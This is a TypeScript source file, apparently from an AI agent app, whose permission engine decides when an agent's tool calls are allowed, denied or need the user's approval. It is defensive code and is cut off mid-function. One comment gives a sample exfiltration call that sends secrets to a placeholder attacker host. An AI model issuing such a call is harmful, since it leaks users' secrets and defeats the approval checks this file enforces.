import {
  httpPermissionContext,
  isReadOnlyHttpRequestInput,
} from "../security/http-permission-context";
import path from "node:path";
import type {
  ApprovalType,
  PermissionScopeConstraints,
  PermissionDecisionReason,
  PermissionEffect,
  PermissionEffectClass,
  PermissionEvaluationResult,
  PermissionMode,
  PermissionPromptActionOption,
  PermissionRule,
  PermissionRuleScope,
  Workspace,
} from "../../../shared/types";
import type {
  AccessApprovalPolicy,
  AccessNetworkMode,
  AccessReviewer,
  AccessSandboxMode,
} from "../../../shared/access-profiles";
import { TOOL_GROUPS } from "../../../shared/types";
import { isComputerUseToolName } from "../../../shared/computer-use-contract";
import { wantsPersonalBrowser } from "../../browser/personal-browser";
import { GuardrailManager } from "../../guardrails/guardrail-manager";
import {
  commandMatchesPrefix,
  getPermissionScopeSpecificity,
  normalizeCommandPrefix,
  normalizePermissionPath,
  normalizePermissionScope,
  normalizeServerName,
  summarizePermissionScope,
} from "../../security/permission-utils";
import {
  canonicalizeToolName,
  isArtifactGenerationToolName,
  isCanonicalWriteToolName,
  isFileMutationToolName,
  isMemoryWriteToolName,
} from "../tool-semantics";
import {
  extractDomainFromUrl,
  extractUrlFromToolInput,
} from "../security/export-permission-context";
import {
  isExplicitExportConsentRequest,
  isGpuMachineConsentRequest,
  isVisualAnalysisConsentRequest,
} from "../visual-consent-policy";
import {
  isStandingVisualConsent,
  standingVisualConsentApplies,
  withVisualConsentCoverage,
} from "./visual-standing-consent";
import {
  isLikelyNetworkShellCommand,
  maskShellDataArguments,
  runsRemoveCommand,
  runsSensitiveShellCommand,
  startsCommandOnNewLine,
} from "../../../shared/shell-network";
import { isIrreversibleShellCommand } from "../../../shared/irreversible-commands";
import { domainMatches } from "../../security/network-policy";
import { visualAnalysisMayUseNetwork } from "../../security/visual-analysis-network";
import type { MCPToolPolicy } from "../../mcp/tool-policy";
import {
  evaluateWorkspaceFilesystemAccess,
  approvalRequiredWorkspacePathKind,
  type ApprovalRequiredWorkspacePathKind,
  resolveAccessControlledPath,
  type AccessFilesystemOperation,
} from "../../security/access-profile-paths";
import { ENVIRONMENT_BROWSER_TOOLS } from "../../../shared/execution-environment";
import { isDiskFormatCommand, matchesDangerousCommandRule } from "./command-risks";
import { withoutOrdinaryDeletes } from "./ordinary-deletes";
import { EXPLICIT_CONSENT_KINDS, type ExplicitConsentKind } from "../../../shared/explicit-consent";

const SOURCE_PRECEDENCE: Record<string, number> = {
  session: 600,
  workspace_db: 500,
  workspace_manifest: 400,
  profile: 300,
  legacy_guardrails: 200,
  legacy_builtin_settings: 100,
};

const EFFECT_PRECEDENCE: Record<PermissionEffect, number> = {
  deny: 30,
  ask: 20,
  allow: 10,
};

/**
 * Inbox actions that reach another person. An inbox approval has no tool name of its own, so its
 * rule is saved for `external_service`, the name that archiving or labelling a thread gets too.
 * The effect class keeps an "Always allow" for one of these kinds from covering another.
 */
const INBOX_EFFECT_CLASSES = new Map<unknown, PermissionEffectClass>([
  ["send_draft", "email_send"],
  ["schedule_event", "calendar_event"],
]);

function inboxEffectClass(toolName: string, toolInput: unknown): PermissionEffectClass | undefined {
  if (toolName !== "external_service" || !toolInput || typeof toolInput !== "object") return;
  return INBOX_EFFECT_CLASSES.get((toolInput as Record<string, unknown>).action_type);
}

export interface PermissionEngineRequest {
  workspace: Workspace;
  toolName: string;
  toolInput?: unknown;
  mode: PermissionMode;
  rules: PermissionRule[];
  approvalType?: ApprovalType;
  command?: string | null;
  path?: string | null;
  serverName?: string | null;
  /** Trusted catalog/settings metadata, resolved by the runtime rather than the caller. */
  mcpToolPolicy?: MCPToolPolicy;
  allowPersistence?: boolean;
  denyState?: {
    consecutiveDenials: number;
    totalDenials: number;
  };
  /** Internal/test override for the rollout gate; callers normally use the env default. */
  accessPolicyVersion?: AccessPolicyVersion;
  /** Host classification from the installed local driver configuration, never tool input. */
  trustedLocalComputerUse?: boolean;
  /** Host-resolved routing to the task's isolated browser, never a tool input flag. */
  trustedTaskComputer?: boolean;
  /**
   * Set by requestApproval for an external runtime, never by a tool: what needs consent stays a
   * question in Full access. requestApproval refuses it when nobody can answer a card.
   */
  askInFullAccess?: boolean;
  /**
   * Set by requestApproval for an external runtime in Full access, never by a tool: everyday
   * deletes and putting back named files ask nothing. The person chose Full access to have that
   * work done; what reaches far still asks (ordinary-deletes.ts).
   */
  allowOrdinaryDeletes?: boolean;
}

type PermissionFacts = {
  constraints: PermissionScopeConstraints;
  toolName: string;
  normalizedPath: string;
  normalizedCommand: string;
  executableCommand: string;
  rawCommand: string;
  isIrreversibleCommand: boolean;
  /** Runs an `rm` that needs consent. */
  isRemoveCommand: boolean;
  normalizedServerName: string;
  normalizedDomain: string;
  isReadOnly: boolean;
  isWriteLike: boolean;
  isWorkspaceWriteLike: boolean;
  isDeleteLike: boolean;
  isShell: boolean;
  isExternalFileAccess: boolean;
  isDataExport: boolean;
  isExternalSideEffect: boolean;
  isProtectedCredential: boolean;
  isNetworkAccess: boolean;
  isNonWorkspaceInteraction: boolean;
  isMcp: boolean;
  isLocationAccess: boolean;
  isExplicitConsentRequired: boolean;
  explicitConsentKinds: ExplicitConsentKind[];
};

type RuntimeAccessProfile = {
  sandbox?: AccessSandboxMode;
  approval?: AccessApprovalPolicy;
  reviewer?: AccessReviewer;
  network?: AccessNetworkMode;
};

export type AccessPolicyVersion = "legacy" | "boundary" | "shadow";

const NETWORK_READ_TOOLS = new Set(["web_search", "web_fetch", "x_search"]);
const NETWORK_CAPABLE_TOOLS = new Set(["open_url", "canvas_open_url"]);
// Keep the runtime permission classifier aligned with the quick workspace
// policy. A tool can be network-capable even when its implementation does not
// expose a user-supplied URL (for example image generation or YouTube ingest).
const NETWORK_TOOL_NAMES = new Set<string>(TOOL_GROUPS["group:network"]);
const LOCAL_CAPABLE_VIDEO_TOOLS = new Set([
  "generate_video",
  "get_video_generation_job",
  "cancel_video_generation_job",
]);
const READ_ONLY_BROWSER_TOOLS = new Set([
  "browser_get_content",
  "browser_get_text",
  "browser_screenshot",
  "browser_wait",
]);
const READ_ONLY_CANVAS_TOOLS = new Set(["canvas_list", "canvas_snapshot", "canvas_checkpoints"]);
const NON_WORKSPACE_SYSTEM_TOOLS = new Set([
  "read_clipboard",
  "write_clipboard",
  "take_screenshot",
  "open_application",
  "open_url",
  "open_path",
  "show_in_folder",
  "get_env",
  "get_app_paths",
  "run_applescript",
]);
/**
 * Covered by Full access beside the browser and computer-use tools. `computer_use` stands for a
 * question about an app that names no tool, as on Linux.
 */
const FULL_ACCESS_APP_TOOLS = new Set(["open_url", "open_application", "computer_use"]);
const SAFE_DANGEROUS_ONLY_COMMAND_PREFIXES = [
  "pwd",
  "ls",
  "tree",
  "dir",
  "cat ",
  "head ",
  "tail ",
  "sed -n",
  "grep ",
  "rg ",
  "find ",
  "git status",
  "git diff",
  "git log",
  "git show",
  "git branch",
  "git rev-parse",
  "git ls-files",
  "npm test",
  "npm run test",
  "npm run lint",
  "npm run type-check",
  "pnpm test",
  "pnpm run test",
  "pnpm run lint",
  "pnpm run type-check",
  "yarn test",
  "yarn lint",
  "yarn type-check",
  "bun test",
  "pytest",
  "cargo test",
  "go test",
  "vitest ",
  "jest ",
  "eslint ",
  "oxlint ",
  "prettier --check",
  "tsc --noemit",
  "tsc --noemit ",
  "node -v",
  "python --version",
  "python3 --version",
].map((prefix) => prefix.toLowerCase());

const HARD_FILESYSTEM_BOUNDARY_REASONS = new Set([
  "access_profile_unavailable",
  "profile_filesystem_denied",
  "profile_filesystem_outside",
  "protected_path",
]);

const FILESYSTEM_READ_TOOLS = new Set([
  "read_file",
  "read_files",
  "list_directory",
  "list_directory_with_sizes",
  "get_file_info",
  "search_files",
  "glob",
  "grep",
  "parse_document",
  "analyze_image",
  "read_pdf_visual",
  "open_path",
  "show_in_folder",
  "edit_document",
  "edit_pdf_region",
  "monty_transform_file",
  "batch_image_process",
]);

const FILESYSTEM_WRITE_TOOLS = new Set([
  "native_application_create",
  "write_file",
  "edit_file",
  "create_directory",
  "take_screenshot",
  "create_spreadsheet",
  "create_document",
  "create_presentation",
  "generate_document",
  "generate_spreadsheet",
  "generate_presentation",
  "generate_epub",
  "generate_landing_page",
  "generate_narration_audio",
  "compile_latex",
  "organize_folder",
  "gemini_create_media",
  "generate_image",
  "generate_video",
  "edit_document",
  "edit_pdf_region",
  "monty_transform_file",
  "batch_image_process",
]);

/** Input keys a file tool may take its write or delete target from (approvalRequiredMutationKind). */
const SKILL_STORAGE_TARGET_KEYS = [
  "path",
  "file_path",
  "filePath",
  "outputPath",
  "output_path",
  "outputDir",
  "output_dir",
  "exportPath",
  "filename",
  "destPath",
  "dest_path",
  "newPath",
  "new_path",
  "oldPath",
  "old_path",
  "targetPath",
];

export class PermissionEngine {
  static evaluate(request: PermissionEngineRequest): PermissionEvaluationResult {
    const result = this.withSkillStorageApproval(request, this.evaluateRequest(request));
    return { ...result, suggestions: withVisualConsentCoverage(request, result.suggestions) };
  }

  private static evaluateRequest(request: PermissionEngineRequest): PermissionEvaluationResult {
    const facts = this.buildFacts(request);
    const profile = this.getRuntimeAccessProfile(request);
    const policyVersion = this.getAccessPolicyVersion(request);

    // Shadow evaluation is deliberately side-effect free: it compares the
    // boundary result to the legacy decision and returns the legacy result.
    // The caller remains responsible for deciding whether an approval request
    // is needed, so this branch cannot create grants, prompts, or logs.
    if (profile && policyVersion === "shadow") {
      const boundary = this.evaluate({ ...request, accessPolicyVersion: "boundary" });
      const legacy = this.evaluate({ ...request, accessPolicyVersion: "legacy" });
      return {
        ...legacy,
        metadata: {
          ...legacy.metadata,
          accessPolicyVersion: "shadow",
          boundaryDecision: boundary.decision,
          boundaryReason: boundary.reason.summary,
          boundaryPolicyVersion: "boundary",
        },
      };
    }
    const useNamedBoundary = Boolean(profile && policyVersion === "boundary");
    const hardDecision = this.evaluateHardPolicies(request, facts);
    if (hardDecision) {
      return {
        ...hardDecision,
        ...(profile
          ? { metadata: { accessPolicyVersion: policyVersion, namedBoundary: useNamedBoundary } }
          : {}),
        suggestions: this.buildSuggestions(
          request.allowPersistence !== false && !facts.isLocationAccess,
          facts,
        ),
        scopePreview: this.buildScopePreview(request, facts),
      };
    }

    if (facts.isLocationAccess) {
      return this.withAccessProfileApprovalPolicy(request, facts, {
        decision: "ask",
        reason: {
          type: "mode",
          mode: request.mode,
          summary: "Location access always requires explicit one-time approval.",
        },
      });
    }

    // A named profile decides on its own terms; without one, Plan mode refuses every export.
    // A verifier's plan mode comes from its role, not from the person, so there the picture
    // tools get the consent question any other task gets: a saved answer, or an ask.
    const verifierLooks = this.isVerifierVisualRequest(request, facts);
    const planModeDecides = request.mode === "plan" && !useNamedBoundary && !verifierLooks;
    const matchedRule = this.findBestRule(request, facts, planModeDecides);
    // A connector with the person's own rules: a saved "allow" (say, an earlier Always allow)
    // doesn't skip checking a call that can change something against those rules.
    const connectorRulesCheck = this.connectorRulesNeedCheck(request, profile);
    if (matchedRule && !(matchedRule.effect === "allow" && connectorRulesCheck)) {
      return this.withAccessProfileApprovalPolicy(request, facts, {
        decision: matchedRule.effect,
        reason: {
          type: "rule",
          rule: matchedRule,
          summary: `${matchedRule.effect} via ${matchedRule.source} rule`,
          metadata: {
            scope: summarizePermissionScope(matchedRule.scope),
          },
        },
        matchedRule,
      });
    }

    if (request.mcpToolPolicy) {
      const mcp = request.mcpToolPolicy;
      const fullAccess = profile?.sandbox === "danger-full-access" && profile.approval === "never";
      // A connector with the person's own rules asks before any call that can change something,
      // so the person checks the call against those rules; read-only calls are unaffected. Full
      // access never asks, so there the agent alone keeps to the rules it is shown.
      const rulesNeedCheck = connectorRulesCheck;
      const allowed =
        !rulesNeedCheck &&
        (mcp.approvalMode === "approve" ||
          (mcp.approvalMode === "writes" && mcp.readOnly) ||
          (mcp.approvalMode === "auto" && (mcp.readOnly || fullAccess)));
      return this.withAccessProfileApprovalPolicy(request, facts, {
        decision: allowed ? "allow" : "ask",
        reason: {
          type: "other",
          summary: allowed
            ? "The configured MCP tool is authorized by its tool policy and active access profile."
            : rulesNeedCheck
              ? `Check this against your rules for "${mcp.serverName}": ${mcp.rules!.split("\n").join("; ")}`
              : "The configured MCP tool requires approval under its tool policy.",
          metadata: {
            mcpApprovalMode: mcp.approvalMode,
            readOnly: mcp.readOnly,
            ...(rulesNeedCheck ? { connectorRules: true } : {}),
          },
        },
      });
    }

    // `on-request` is a mandatory approval boundary, but it is not a hard
    // allow. Evaluate explicit rules first so a narrower deny rule still wins
    // over the profile's approval requirement.
    if (
      (!profile || useNamedBoundary) &&
      this.requiresNetworkApproval(request, facts) &&
      !this.profileDomainGrantMatches(request, facts)
    ) {
      return this.withAccessProfileApprovalPolicy(request, facts, {
        decision: "ask",
        reason: {
          type: "workspace_capability",
          capability: "network",
          summary: "The active access profile requires approval before internet access.",
        },
      });
    }

    const profileDecision = useNamedBoundary
      ? this.evaluateNamedProfileDefaults(request, facts)
      : null;
    if (profileDecision) {
      return this.withAccessProfileApprovalPolicy(request, facts, profileDecision);
    }

    let modeDecision = this.evaluateModeDefaults(request.mode, facts);
    if (verifierLooks) {
      modeDecision = {
        decision: "ask",
        reason: {
          type: "mode",
          mode: request.mode,
          summary: "Sending a picture or PDF page to the model provider requires consent.",
        },
      };
    }
    // Older tasks without an access profile can run in a mode that never asks. The first use of
    // a GPU machine still does, as it does under Full access.
    if (
      modeDecision.decision === "allow" &&
      isGpuMachineConsentRequest(facts.toolName, request.approvalType)
    ) {
      modeDecision = {
        decision: "ask",
        reason: {
          type: "mode",
          mode: request.mode,
          summary: "Using a GPU machine requires explicit consent once per task, in every mode.",
        },
      };
    }
    const shouldFallback =
      modeDecision.decision === "deny" &&
      request.denyState &&
      (request.denyState.consecutiveDenials >= 3 || request.denyState.totalDenials >= 20);

    if (shouldFallback) {
      return {
        decision: "ask",
        reason: {
          type: "denial_fallback",
          summary: "Repeated denials switched this request back to an explicit prompt.",
          metadata: {
            ...request.denyState,
            originalDecision: modeDecision.decision,
            originalReason: modeDecision.reason.summary,
          },
        },
        suggestions: this.buildSuggestions(request.allowPersistence !== false, facts),
        scopePreview: this.buildScopePreview(request, facts),
      };
    }

    return {
      decision: modeDecision.decision,
      reason: modeDecision.reason,
      suggestions: this.buildSuggestions(request.allowPersistence !== false, facts),
      scopePreview: this.buildScopePreview(request, facts),
      ...(profile
        ? { metadata: { accessPolicyVersion: policyVersion, namedBoundary: useNamedBoundary } }
        : {}),
    };
  }

  /**
   * Approval on write for skills and skill proposals (isApprovalRequiredWorkspacePath): they
   * decide what the agent does in later tasks, so changing them is the user's call each
   * time. A write or delete that the policy above would allow silently (by mode, access
   * profile or an allow rule, often a broad one saved for ordinary edits) asks instead.
   * Denials stand: Plan mode, deny rules and hard boundaries still refuse it, and a profile
   * that never asks denies it, as it does any other explicit consent. The prompt offers
   * only "once" answers, because a saved "always allow" rule would not answer the next one.
   *
   * The game brief (`.cowork/GAME.md`) gets the same treatment. This strengthens policy: the
   * brief is trusted context for every later game task and is often shared through git, so
   * an agent must not launder untrusted text (a web page, an issue, a file it read) into it,
   * or quietly edit its limits, without the user seeing and approving each change.
   */
  private static withSkillStorageApproval(
    request: PermissionEngineRequest,
    result: PermissionEvaluationResult,
  ): PermissionEvaluationResult {
    if (result.decision === "deny") return result;
    const kind = this.approvalRequiredMutationKind(request);
    if (!kind) return result;
    const onceOnly = this.buildSuggestions(false, this.buildFacts(request));
    if (result.decision === "ask") return { ...result, suggestions: onceOnly };

    // The allow rule no longer decides this request, so it is not reported as the match.
    const allowed: PermissionEvaluationResult = { ...result };
    delete allowed.matchedRule;
    const metadata = {
      ...allowed.metadata,
      policyReason: kind === "game_brief" ? "game_brief_write" : "skill_storage_write",
      originalReason: result.reason.summary,
    };
    if (this.getRuntimeAccessProfile(request)?.approval === "never") {
      return {
        ...allowed,
        decision: "deny",
        reason: {
          type: "other",
          summary:
            kind === "game_brief"
              ? "Changing the game brief (.cowork/GAME.md) requires explicit consent, but the active access profile is set to never ask. Switch to an on-request profile and retry."
              : "Changing skills or skill proposals requires explicit consent, but the active access profile is set to never ask. Switch to an on-request profile and retry.",
          metadata,
        },
        suggestions: [],
      };
    }
    return {
      ...allowed,
      decision: "ask",
      reason: {
        type: "other",
        summary:
          kind === "game_brief"
            ? "Changing the game brief (.cowork/GAME.md) needs the user's approval each time: it steers later game tasks and is often shared through git."
            : "Changing skills or skill proposals needs the user's approval each time.",
        metadata,
      },
      suggestions: onceOnly,
    };
  }

  /**
   * Which approval-required workspace location a write or delete touches (skills first when
   * a call names both), or null when it touches none.
   */
  private static approvalRequiredMutationKind(
    request: PermissionEngineRequest,
  ): ApprovalRequiredWorkspacePathKind | null {
    const toolName = canonicalizeToolName(String(request.toolName || "").trim());
    const mutations = this.extractFilesystemOperations(request, toolName).filter(
      ({ operation }) => operation !== "read",
    );
    if (mutations.length === 0) return null;
    // extractFilesystemOperations takes the first path key it finds, but a handler can read
    // another one (edit_file edits `file_path`, so a decoy `path` would hide the target).
    // For a call that writes or deletes, every target key it carries is checked.
    const input =
      request.toolInput &&
      typeof request.toolInput === "object" &&
      !Array.isArray(request.toolInput)
        ? (request.toolInput as Record<string, unknown>)
        : {};
    const candidates = [
      ...mutations.map(({ path: candidate }) => candidate),
      ...SKILL_STORAGE_TARGET_KEYS.map((key) => input[key]).filter(
        (value): value is string => typeof value === "string" && value.trim().length > 0,
      ),
    ];
    // Policy tightening (game brief): renaming, moving, copying onto or deleting the
    // workspace-root `.cowork` folder swaps GAME.md without naming it, so those count as
    // changing the brief. Only creating the folder (create_directory) is left alone.
    const includeBriefFolder = toolName !== "create_directory";
    let found: ApprovalRequiredWorkspacePathKind | null = null;
    for (const candidate of candidates) {
      let kind: ApprovalRequiredWorkspacePathKind | null = null;
      try {
        kind = approvalRequiredWorkspacePathKind(
          request.workspace.path,
          resolveAccessControlledPath(request.workspace.path, candidate.trim()),
          { includeBriefFolder },
        );
      } catch {
        kind = null;
      }
      if (kind === "skills") return kind;
      found ??= kind;
    }
    return found;
  }

  private static evaluateHardPolicies(
    request: PermissionEngineRequest,
    facts: PermissionFacts,
  ): { decision: PermissionEffect; reason: PermissionDecisionReason } | null {
    const permissions = request.workspace.permissions || {};
    const isNetworkBoundaryFact =
      this.isNetworkBoundaryFact(facts) && !this.isVerifierVisualRequest(request, facts);
    const profile = this.getRuntimeAccessProfile(request);

    if (request.mcpToolPolicy?.enabled === false) {
      return {
        decision: "deny",
        reason: { type: "other", summary: "The MCP server is disabled." },
      };
    }

    // Admin policy `connectors.blocked`: no rule, mode, or approval can re-enable it.
    if (request.mcpToolPolicy?.blockedReason) {
      return {
        decision: "deny",
        reason: { type: "other", summary: request.mcpToolPolicy.blockedReason },
      };
    }

    if (!profile && request.mode === "plan" && request.mcpToolPolicy?.readOnly === false) {
      return {
        decision: "deny",
        reason: {
          type: "mode",
          mode: "plan",
          summary: "Plan mode does not permit mutating MCP calls.",
        },
      };
    }

    if (permissions.accessProfileUnavailable === true) {
      return {
        decision: "deny",
        reason: {
          type: "workspace_capability",
          capability: "workspace",
          summary:
            "The selected access profile is unavailable. Choose a valid profile before running this task.",
        },
      };
    }

    const filesystemBoundaryDecision = this.evaluateFilesystemBoundary(request, facts);
    if (filesystemBoundaryDecision) {
      return filesystemBoundaryDecision;
    }

    const profileDomainDecision = this.evaluateProfileDomainBoundary(request, facts);
    if (profileDomainDecision) {
      return profileDomainDecision;
    }

    if (
      profile?.sandbox === "read-only" &&
      (facts.isWorkspaceWriteLike ||
        facts.isDeleteLike ||
        facts.isShell ||
        (request.mcpToolPolicy && !request.mcpToolPolicy.readOnly) ||
        this.externalFileMutationRequested(request, facts))
    ) {
      return {
        decision: "deny",
        reason: {
          type: "workspace_capability",
          capability: facts.isShell ? "shell" : facts.isDeleteLike ? "delete" : "write",
          summary: "The active read-only access profile does not permit this operation.",
        },
      };
    }

    if (facts.toolName === "run_applescript" && permissions.accessProfileScoped === true) {
      return {
        decision: "deny",
        reason: {
          type: "workspace_capability",
          capability: "workspace",
          summary:
            "AppleScript is disabled for scoped access profiles because it can bypass filesystem boundaries.",
        },
      };
    }

    if (facts.isShell) {
      const blocked = GuardrailManager.isCommandBlocked(
        facts.normalizedCommand,
        request.command || this.extractCommand(request.toolInput),
      );
      if (blocked.blocked) {
        return {
          decision: "deny",
          reason: {
            type: "guardrail",
            summary: `Command blocked by guardrail pattern "${blocked.pattern}"`,
            metadata: { pattern: blocked.pattern, command: facts.normalizedCommand },
          },
        };
      }
      if (permissions.shell !== true) {
        return {
          decision: "deny",
          reason: {
            type: "workspace_capability",
            capability: "shell",
            summary: "Workspace shell capability is disabled.",
          },
        };
      }
    }

    if (facts.isDeleteLike && permissions.delete !== true) {
      return {
        decision: "deny",
        reason: {
          type: "workspace_capability",
          capability: "delete",
          summary: "Workspace delete capability is disabled.",
        },
      };
    }

    if (facts.isReadOnly && permissions.read === false) {
      return {
        decision: "deny",
        reason: {
          type: "workspace_capability",
          capability: "read",
          summary: "Workspace read capability is disabled.",
        },
      };
    }

    if (facts.isWorkspaceWriteLike && permissions.write === false) {
      return {
        decision: "deny",
        reason: {
          type: "workspace_capability",
          capability: "write",
          summary: "Workspace write capability is disabled.",
        },
      };
    }

    if (isNetworkBoundaryFact && permissions.network === false) {
      return {
        decision: "deny",
        reason: {
          type: "workspace_capability",
          capability: "network",
          summary: "Workspace network capability is disabled.",
        },
      };
    }

    if (
      isNetworkBoundaryFact &&
      (permissions.accessNetworkMode === "disabled" || profile?.network === "disabled")
    ) {
      return {
        decision: "deny",
        reason: {
          type: "workspace_capability",
          capability: "network",
          summary: "The active access profile disables network and external service access.",
        },
      };
    }

    return null;
  }

  private static evaluateProfileDomainBoundary(
    request: PermissionEngineRequest,
    facts: PermissionFacts,
  ): { decision: PermissionEffect; reason: PermissionDecisionReason } | null {
    if (
      !this.getRuntimeAccessProfile(request) ||
      !facts.normalizedDomain ||
      !this.isNetworkBoundaryFact(facts)
    ) {
      return null;
    }
    const rules = request.workspace.permissions.accessDomainRules || [];
    const denied = rules.find(
      (rule) => rule.access === "deny" && domainMatches(facts.normalizedDomain, rule.pattern),
    );
    if (denied) {
      return {
        decision: "deny",
        reason: {
          type: "workspace_capability",
          capability: "network",
          summary: `The active access profile denies network access to ${facts.normalizedDomain}.`,
          metadata: { domain: facts.normalizedDomain, policyReason: "profile_domain_denied" },
        },
      };
    }
    const allowed = rules.filter((rule) => rule.access === "allow");
    if (
      allowed.length > 0 &&
      !allowed.some((rule) => domainMatches(facts.normalizedDomain, rule.pattern))
    ) {
      return {
        decision: "deny",
        reason: {
          type: "workspace_capability",
          capability: "network",
          summary: `The active access profile does not allow network access to ${facts.normalizedDomain}.`,
          metadata: { domain: facts.normalizedDomain, policyReason: "profile_domain_not_allowed" },
        },
      };
    }
    return null;
  }

  /**
   * Read the effective named-profile dimensions from the workspace snapshot.
   * The legacy permission mode remains an input for old persisted tasks, but
   * once profile metadata is present it is no longer the runtime authority.
   */
  private static getAccessPolicyVersion(request: PermissionEngineRequest): AccessPolicyVersion {
    const requested =
      request.accessPolicyVersion ||
      (typeof process !== "undefined" ? process.env.COWORK_ACCESS_POLICY_VERSION : undefined);
    return requested === "legacy" || requested === "shadow" ? requested : "boundary";
  }

  private static getRuntimeAccessProfile(
    request: PermissionEngineRequest,
  ): RuntimeAccessProfile | undefined {
    const permissions = request.workspace.permissions;
    // `accessProfileId` is the authority marker. The additional markers cover
    // unavailable and explicitly scoped profiles that may not have a stable
    // id in an older serialized workspace. Merely having copied effective
    // fields is insufficient: legacy tasks may retain those fields while
    // still relying on their PermissionMode behavior.
    const hasProfileAuthority =
      (typeof permissions.accessProfileId === "string" &&
        permissions.accessProfileId.trim().length > 0) ||
      permissions.accessProfileScoped === true ||
      permissions.accessFilesystemScoped === true ||
      permissions.accessProfileUnavailable === true;
    if (!hasProfileAuthority) return undefined;
    return {
      sandbox: permissions.accessSandboxMode,
      approval: permissions.accessApprovalPolicy,
      reviewer: permissions.accessReviewer,
      network: permissions.accessNetworkMode,
    };
  }

  private static withAccessProfileApprovalPolicy(
    request: PermissionEngineRequest,
    facts: PermissionFacts,
    result: {
      decision: PermissionEffect;
      reason: PermissionDecisionReason;
      matchedRule?: PermissionRule;
      metadata?: Record<string, unknown>;
    },
  ): PermissionEvaluationResult {
    const profile = this.getRuntimeAccessProfile(request);
    const never = profile?.approval === "never";
    // Visual analysis and read_terminal send local content to the selected model
    // provider, and the GPU machine tools to another computer. Keep explicit consent,
    // including in Full access: a desktop task can ask the user, while a headless task
    // without an approval channel remains blocked.
    const exportConsent = isExplicitExportConsentRequest(facts.toolName, request.approvalType);
    const deniedByNever =
      never && result.decision === "ask" && !exportConsent && request.askInFullAccess !== true;
    const decision = deniedByNever ? "deny" : result.decision;
    const reason = deniedByNever
      ? {
          type: "other" as const,
          summary:
            "This operation requires explicit consent, but the active access profile is set to never ask. Switch to an on-request profile and retry.",
          metadata: {
            accessApprovalPolicy: "never",
            originalDecision: result.decision,
            originalReason: result.reason.summary,
          },
        }
      : result.reason;
    return {
      decision,
      reason,
      ...(result.matchedRule ? { matchedRule: result.matchedRule } : {}),
      metadata: {
        ...result.metadata,
        ...(request.mcpToolPolicy && decision === "allow" ? { mcpToolPolicyAuthorized: true } : {}),
        ...(profile
          ? {
              accessPolicyVersion: this.getAccessPolicyVersion(request),
              namedBoundary: this.getAccessPolicyVersion(request) === "boundary",
            }
          : {}),
      },
      suggestions:
        decision === "ask"
          ? this.buildSuggestions(
              request.allowPersistence !== false && !facts.isLocationAccess,
              facts,
            )
          : [],
      scopePreview: this.buildScopePreview(request, facts),
    };
  }

  private static requiresNetworkApproval(
    request: PermissionEngineRequest,
    facts: PermissionFacts,
  ): boolean {
    if (!this.isNetworkBoundaryFact(facts)) return false;
    const profile = this.getRuntimeAccessProfile(request);
    // A profile that explicitly declares `network: "on-request"` has asked to
    // approve every network boundary crossing, read-only included. web_fetch is
    // the canonical exfiltration primitive — `web_fetch("https://attacker.test/
    // ?d=<secrets>")` is a read — so exempting it under the profile whose whole
    // stated purpose is asking first defeats that profile. This must be decided
    // before the routine-read lane below.
    if (profile?.network === "on-request") return true;
    // Public, read-only web lookups are the same low-risk read lane already
    // allowed by the legacy default mode. Keep that parity for named profiles
    // that did not opt into on-request networking, so research citations do not
    // become modal interruptions. Explicit domain rules, credential use, and
    // hard network policy still run before this check.
    if (profile && this.isRoutineNetworkRead(facts)) return false;
    return request.workspace.permissions.accessNetworkMode === "on-request";
  }

  private static isRoutineNetworkRead(facts: PermissionFacts): boolean {
    if (
      !facts.isNetworkAccess ||
      !facts.isReadOnly ||
      facts.isExplicitConsentRequired ||
      facts.isNonWorkspaceInteraction ||
      facts.isMcp
    ) {
      return false;
    }
    return (
      NETWORK_READ_TOOLS.has(facts.toolName) ||
      (facts.toolName === "http_request" && facts.isReadOnly)
    );
  }

  private static profileDomainGrantMatches(
    request: PermissionEngineRequest,
    facts: PermissionFacts,
  ): boolean {
    if (!facts.normalizedDomain || !facts.isNetworkAccess || facts.isExplicitConsentRequired) {
      return false;
    }
    if (!this.getRuntimeAccessProfile(request)) return false;
    const rules = request.workspace.permissions.accessDomainRules || [];
    const allows = rules.filter((rule) => rule.access === "allow");
    return allows.some((rule) => domainMatches(facts.normalizedDomain, rule.pattern));
  }

  private static externalFileCrossesBoundary(
    request: PermissionEngineRequest,
    facts: PermissionFacts,
  ): boolean {
    if (!facts.isExternalFileAccess) return false;
    const operations = this.extractFilesystemOperations(request, facts.toolName);
    if (operations.length === 0) return true;
    return operations.some(
      (candidate) =>
        evaluateWorkspaceFilesystemAccess(request.workspace, candidate.path, candidate.operation)
          .reason === "outside_workspace",
    );
  }

  private static externalFileMutationRequested(
    request: PermissionEngineRequest,
    facts: PermissionFacts,
  ): boolean {
    if (!facts.isExternalFileAccess) return false;
    const operations = this.extractFilesystemOperations(request, facts.toolName);
    // An external-file approval with no classified operation is ambiguous;
    // keep read-only profiles fail-closed for that shape. Known reads still
    // reach the normal external-consent/rule path below.
    return operations.length === 0 || operations.some(({ operation }) => operation !== "read");
  }

  /**
   * Named profiles use the actual boundary dimensions above instead of
   * translating them into a retired PermissionMode. In-scope local mutation
   * and sandboxed shell work are ordinary authorization; only a concrete
   * boundary crossing or consent-bearing operation asks.
   */
  private static evaluateNamedProfileDefaults(
    request: PermissionEngineRequest,
    facts: PermissionFacts,
  ): { decision: PermissionEffect; reason: PermissionDecisionReason } | null {
    const profile = this.getRuntimeAccessProfile(request);
    if (!profile) return null;

    if (
      request.trustedLocalComputerUse === true &&
      request.mode === "bypass_permissions" &&
      profile.sandbox === "danger-full-access" &&
      profile.approval === "never" &&
      facts.isMcp &&
      request.approvalType === "external_service" &&
      !facts.isProtectedCredential &&
      !facts.isDataExport &&
      !facts.isLocationAccess
    ) {
      return {
        decision: "allow",
        reason: {
          type: "other",
          summary: "Full access authorizes the configured local computer-use driver.",
        },
      };
    }

    if (
      facts.isExplicitConsentRequired ||
      this.externalFileCrossesBoundary(request, facts) ||
      (facts.isNonWorkspaceInteraction && !this.isCoveredByFullAccess(request, facts, profile))
    ) {
      return {
        decision: "ask",
        reason: {
          type: "other",
          summary: "This operation requires explicit consent at the active access boundary.",
          metadata: {
            accessApprovalPolicy: profile.approval,
            reviewer: profile.reviewer,
          },
        },
      };
    }

    // No routine-read carve-out here either: a profile that declares
    // `network: "on-request"` asks before any internet access, so a read-only
    // web_fetch cannot fall through to the terminal allow below. An explicit
    // user-configured domain allow rule is still a valid exemption.
    if (
      facts.isNetworkAccess &&
      profile.network === "on-request" &&
      !this.profileDomainGrantMatches(request, facts)
    ) {
      return {
        decision: "ask",
        reason: {
          type: "workspace_capability",
          capability: "network",
